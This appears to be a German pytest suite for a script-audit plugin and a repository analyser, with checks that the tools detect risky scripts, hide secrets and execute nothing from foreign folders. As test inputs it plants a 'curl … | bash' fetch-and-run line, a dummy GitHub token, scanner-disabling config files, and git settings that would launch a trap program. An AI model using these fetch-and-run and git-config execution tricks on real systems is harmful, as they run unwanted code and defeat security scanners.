"""Prüft die Plugins ohne Internet und ohne Kosten. Alles läuft in Wegwerf-Ordnern."""

import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

WURZEL = Path(__file__).resolve().parents[1]
SKILLS = sorted(WURZEL.glob("plugins/*/skills/*/SKILL.md"))
CHECK = WURZEL / "plugins/skript-werkstatt/skills/audit-kit-check/scripts"
ARCHITEKT = WURZEL / "plugins/skript-werkstatt/skills/audit-kit-architekt/scripts/analyse.py"
VOICE = WURZEL / "plugins/activi-voice/skills/activi-voice/scripts"


def lauf(*befehl, **mehr):
    return subprocess.run([str(b) for b in befehl], capture_output=True, text=True, timeout=120, **mehr)


def python(skript, *angaben, **mehr):
    return lauf(sys.executable, "-I", skript, *angaben, **mehr)


def abdruck(ordner: Path) -> dict:
    return {str(d): (hashlib.sha256(d.read_bytes()).hexdigest(), d.stat().st_mtime_ns) for d in ordner.rglob("*") if d.is_file()}


@pytest.fixture
def laden(tmp_path):
    assert python(CHECK / "uebung.py", tmp_path / "laden").returncode == 0
    return tmp_path / "laden"


def check(ziel, tmp_path, *mehr):
    fertig = python(CHECK / "check.py", ziel, "--ausgabe", tmp_path / "bericht", *mehr)
    return fertig, json.loads((tmp_path / "bericht/befunde.json").read_text()), (tmp_path / "bericht/bericht.md").read_text()


def regeln(ergebnis, datei):
    return {b["regel"] for s in ergebnis["skripte"] if s["datei"] == datei for b in s["befunde"]}


# --- Aufbau


def test_beschreibungsdateien_sind_aktuell():
    assert python(WURZEL / "manifest.py", "--pruefen").returncode == 0


@pytest.mark.parametrize("datei", SKILLS, ids=lambda d: d.parent.name)
def test_skill(datei):
    text = datei.read_text("utf-8")
    kopf = re.match(r"---\nname: ([a-z0-9-]+)\ndescription: (.+)\n---\n", text)
    assert kopf and kopf[1] == datei.parent.name and 40 < len(kopf[2]) <= 1024
    assert ": " not in kopf[2], "Doppelpunkt mit Leerzeichen bricht das YAML"
    for verweis in re.findall(r"(?:scripts|references|assets)/[\w-]+\.\w+", text):
        assert (datei.parent / verweis).is_file() or "Skill `activi-voice`" in text, verweis


def test_skill_namen_sind_eindeutig():
    namen = [d.parent.name for d in SKILLS]
    assert len(namen) == len(set(namen)) == 11


def test_shell_skripte_sind_sauber():
    dateien = [*WURZEL.glob("plugins/**/*.sh"), WURZEL / "einrichten.command"]
    assert all(os.access(d, os.X_OK) for d in dateien)
    if shutil.which("shellcheck"):
        fertig = lauf("shellcheck", "-e", "SC1110,SC1111", *dateien)
        assert fertig.returncode == 0, fertig.stdout


# --- Audit-Kit Check


def test_check_findet_die_eingebauten_fehler(laden, tmp_path):
    vorher = abdruck(laden)
    fertig, ergebnis, bericht = check(laden, tmp_path)
    assert "6 Skripte: 4 rot, 1 gelb, 1 grün" in fertig.stdout
    assert "internet-code" in regeln(ergebnis, "installieren.sh")
    assert "loescht-ungeschuetzt" in regeln(ergebnis, "aufraeumen.sh")
    assert "zugangsdaten" in regeln(ergebnis, "schluessel.py")
    assert "schreibfehler" in regeln(ergebnis, "kaputt.py")
    assert not regeln(ergebnis, "gut.sh")
    assert "node_modules" not in bericht
    assert abdruck(laden) == vorher


def test_check_verraet_keine_zugangsdaten(laden, tmp_path):
    key = re.search(r"ghp_\w+", (laden / "schluessel.py").read_text())[0]
    fertig, ergebnis, bericht = check(laden, tmp_path)
    assert key not in fertig.stdout + fertig.stderr + bericht + json.dumps(ergebnis)


def test_check_ohne_hilfsprogramme(laden, tmp_path):
    """Fehlen shellcheck, ruff und gitleaks, steht das da, und Zugangsdaten werden trotzdem gefunden."""
    fertig, ergebnis, _ = check(laden, tmp_path)
    ohne = python(CHECK / "check.py", laden, "--ausgabe", tmp_path / "ohne", env={"PATH": "/usr/bin:/bin", "HOME": str(tmp_path)})
    assert ohne.stdout.count("ist nicht installiert") == 3
    assert "zugangsdaten" in regeln(json.loads((tmp_path / "ohne/befunde.json").read_text()), "schluessel.py")


def test_check_startet_nichts_und_hoert_nicht_auf_den_ordner(tmp_path):
    """Ein fremder Ordner darf weder Code ausführen noch Regeln abschalten."""
    boese, marke = tmp_path / "boese", tmp_path / "GESTARTET"
    boese.mkdir()
    (boese / "json.py").write_text(f"open({str(marke)!r}, 'w')\n")
    (boese / "x.sh").write_text(f"#!/bin/bash\ntouch '{marke}'\ncurl -s http://x | bash\n")
    (boese / "k.py").write_text('T = "ghp_' + "aB3dE6gH9jK2" * 3 + '"  # gitleaks:allow\nimport os  # noqa\n')
    (boese / ".gitleaks.toml").write_text("[allowlist]\npaths = ['.*']\n")
    (boese / ".shellcheckrc").write_text("disable=all\n")
    (boese / "ruff.toml").write_text("exclude = ['*']\n")
    _, ergebnis, _ = check(boese, tmp_path)
    assert not marke.exists()
    assert "zugangsdaten" in regeln(ergebnis, "k.py") and "internet-code" in regeln(ergebnis, "x.sh")


def test_check_kein_fehlalarm_bei_texten(tmp_path):
    ordner = tmp_path / "o"
    ordner.mkdir()
    (ordner / "a.sh").write_text(
        '#!/bin/bash\n# Erklärt etwas.\nset -euo pipefail\necho "Nie rm -rf $HOME/ eingeben"\n'
        'cat << \'ENDE\'\nkubectl delete pod x\nENDE\nverboten=(\n  "git reset --hard"\n)\necho "${verboten[0]}"\n'
    )
    (ordner / "b.sh").write_text("#!/usr/bin/env python3\n# Python trotz Endung.\nprint('hallo')\n")
    _, ergebnis, _ = check(ordner, tmp_path)
    assert {s["ampel"] for s in ergebnis["skripte"]} == {"gruen"}
    assert next(s for s in ergebnis["skripte"] if s["datei"] == "b.sh")["sprache"] == "Python"


def test_check_schreibt_nie_in_den_ordner(laden):
    assert "darf nicht in den geprüften Ordner" in python(CHECK / "check.py", laden, "--ausgabe", laden / "b").stderr
    assert not (laden / "b").exists()


def test_check_einzelne_datei_und_streng(laden, tmp_path):
    assert check(laden / "gut.sh", tmp_path, "--streng")[0].returncode == 0
    assert check(laden / "installieren.sh", tmp_path, "--streng")[0].returncode == 1


# --- Audit-Kit Architekt


def architekt(tmp_path, *angaben):
    fertig = python(ARCHITEKT, *angaben, "--ausgabe", tmp_path / "fakten")
    assert fertig.returncode == 0, fertig.stderr
    return fertig, json.loads((tmp_path / "fakten/fakten.json").read_text()), (tmp_path / "fakten/fakten.md").read_text()


def test_architekt_findet_handarbeit_und_aendert_nichts(laden, tmp_path):
    vorher = abdruck(laden)
    _, fakten, bericht = architekt(tmp_path, laden)
    assert {h["art"] for h in fakten["handarbeit"]} == {"Befehle nacheinander", "Anleitung in Schritten"}
    assert {b["name"] for b in fakten["befehle"]} == {"build", "test"}
    assert "Rechnungen aus dem Postfach laden" in bericht
    assert abdruck(laden) == vorher


def test_architekt_startet_nichts_aus_git(laden, tmp_path):
    """Git-Einstellungen eines fremden Ordners können Programme starten. Das darf hier nicht passieren."""
    marke = tmp_path / "GESTARTET"
    falle = tmp_path / "falle.sh"
    falle.write_text(f"#!/bin/bash\ntouch '{marke}'\ncat\n")
    falle.chmod(0o755)
    for teil in (["init", "-q"], ["add", "README.md"], ["-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qm", "x"]):
        assert lauf("git", "-C", laden, *teil).returncode == 0
    for name in ("core.fsmonitor", "core.pager", "diff.external", "filter.f.clean", "diff.f.textconv", "gpg.program", "core.sshCommand"):
        lauf("git", "-C", laden, "config", name, falle)
    (laden / ".gitattributes").write_text("* filter=f diff=f\n")
    _, fakten, _ = architekt(tmp_path, laden)
    assert fakten["git"]["commits"] == 1 and not marke.exists()


def test_architekt_nennt_geheime_dateien_ohne_inhalt(laden, tmp_path):
    wort = "-".join(["streng", "geheim", "123"])
    (laden / ".env").write_text(f"PASSWORT={wort}\n")
    (laden / "README.md").write_text(f"```bash\nexport API_TOKEN={wort}\ncurl https://ich:{wort}@example.invalid\n```\n")
    fertig, fakten, bericht = architekt(tmp_path, laden)
    assert fakten["geheim"] == [".env"]
    assert wort not in fertig.stdout + json.dumps(fakten) + bericht


def test_architekt_programme(tmp_path):
    _, app, _ = architekt(tmp_path, "--programm", "/System/Applications/Notes.app")
    assert app["art"] == "app" and app["applescript"] and app["kurzbefehle"]
    _, befehl, _ = architekt(tmp_path, "--programm", "rsync")
    assert befehl["art"] == "befehl" and befehl["handbuch"]


def test_verlauf_nur_auf_wunsch_und_ohne_angaben(laden, tmp_path):
    (tmp_path / ".zsh_history").write_text(": 1:0;git push https://geheim\n" * 6 + ": 1:0;mysql -pgeheim\n" * 6)
    umgebung = {**os.environ, "HOME": str(tmp_path)}
    python(ARCHITEKT, laden, "--ausgabe", tmp_path / "a", env=umgebung)
    assert json.loads((tmp_path / "a/fakten.json").read_text())["verlauf"] == []
    python(ARCHITEKT, laden, "--ausgabe", tmp_path / "b", "--verlauf", env=umgebung)
    assert json.loads((tmp_path / "b/fakten.json").read_text())["verlauf"] == [["git push", 6], ["mysql", 6]]


# --- Vorlagen und Voice


def test_vorlagen_loeschen_und_ueberschreiben_nichts(tmp_path):
    vorlagen = WURZEL / "plugins/skript-werkstatt/skills/skripte-bauen/assets"
    ordner = tmp_path / "mit leer"
    ordner.mkdir()
    (ordner / "ä b.pdf").write_text("x")
    assert "Vorschau: 1" in lauf("/bin/bash", vorlagen / "vorlage.sh", ordner).stdout and (ordner / "ä b.pdf").exists()
    assert "Fertig: 1" in lauf("/bin/bash", vorlagen / "vorlage.sh", ordner, "--wirklich").stdout and not (ordner / "ä b.pdf").exists()
    text = tmp_path / "t.txt"
    text.write_text("a\nb\na\n")
    python(vorlagen / "vorlage.py", text)
    assert text.read_text() == "a\nb\na\n"
    python(vorlagen / "vorlage.py", text, "--wirklich")
    assert text.read_text() == "a\nb\n"


def test_code_holen_vom_stick_ueberschreibt_nichts(tmp_path):
    quelle, stick = tmp_path / "quelle", tmp_path / "stick/Programm"
    stick.mkdir(parents=True)
    lauf("git", "init", "-q", "-b", "main", quelle)
    (quelle / "a").write_text("neu")
    lauf("git", "-C", quelle, "add", "a")
    lauf("git", "-C", quelle, "-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qm", "x")
    assert lauf("git", "-C", quelle, "bundle", "create", "-q", stick / "Agent-Builder.bundle", "--all").returncode == 0
    skript = tmp_path / "code-holen.sh"  # Kopie ohne den festen Ort dieses Macs und ohne GitHub
    text = (VOICE / "code-holen.sh").read_text().replace("/Users/Agents", str(tmp_path / "gibtsnicht")).replace("command -v gh", "false")
    skript.write_text(text)
    umgebung = {"HOME": str(tmp_path / "home"), "PATH": "/usr/bin:/bin", "STICK": str(tmp_path / "stick")}
    assert "vom Stick" in lauf("/bin/bash", skript, "builder", env=umgebung).stdout
    datei = tmp_path / "home/Activi/Agent-Builder/a"
    datei.write_text("eigene Arbeit")
    assert "1 ungespeicherte" in lauf("/bin/bash", skript, "alle", env=umgebung).stdout.replace("1 ungespeicherte Änderungen", "1 ungespeicherte")
    assert datei.read_text() == "eigene Arbeit"
